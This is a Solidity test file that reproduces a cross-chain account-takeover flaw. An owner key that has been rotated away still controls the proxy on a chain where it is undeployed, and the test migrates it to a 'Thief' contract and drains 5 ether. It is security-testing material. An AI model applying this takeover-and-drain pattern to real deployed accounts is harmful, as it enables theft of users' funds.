// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Bootloader} from "../src/Bootloader.sol";
import {Signer} from "../src/auth/Signer.sol";
import {AccountSetup} from "./helpers/AccountSetup.sol";

contract Thief {
    function take() external {}

    function drain(address payable to) external {
        to.transfer(address(this).balance);
    }
}

contract UndeployedChainTest is AccountSetup {
    uint256 internal constant CHAIN_B = 8453;
    address payable internal constant LOOT = payable(address(0x10075));

    Bootloader private boot;
    address private thief;

    function setUp() public override {
        _base();
        boot = Bootloader(proxy);
        thief = address(new Thief());
    }

    function _only(bytes memory data) private pure returns (bytes[] memory calls) {
        calls = new bytes[](1);
        calls[0] = data;
    }

    function _rotate(address current, uint256 nonce, uint256 nextKey) private view returns (bytes memory) {
        Signer memory next = _ecdsa(vm.addr(nextKey));
        bytes32 state = keccak256(abi.encode(address(core), nonce, _ecdsa(current)));
        return abi.encodeCall(Bootloader.setSigner, (next, _raw(nextKey, _proofDigest(state, next))));
    }

    function testRotatedAwayKeyStillTakesOverWhereTheProxyIsNotDeployed() public {
        uint256 fresh = vm.snapshotState();
        bytes[] memory rotation = _only(_rotate(owner, 0, OTHER_KEY));
        issuer.createAccount(
            _ecdsa(owner), rotation, _sig(OWNER_KEY, _bootHash(proxy, address(this), _ecdsa(owner), 0, rotation))
        );
        assertEq(boot.signer().key, abi.encodePacked(other));

        vm.revertToState(fresh);
        vm.chainId(CHAIN_B);
        vm.deal(proxy, 5 ether);
        bytes[] memory grab = _migration(thief, abi.encodeCall(Thief.take, ()));
        issuer.createAccount(
            _ecdsa(owner), grab, _sig(OWNER_KEY, _bootHash(proxy, address(this), _ecdsa(owner), 0, grab))
        );
        assertEq(_target(), thief);
        Thief(proxy).drain(LOOT);
        assertEq(LOOT.balance, 5 ether);
    }
}
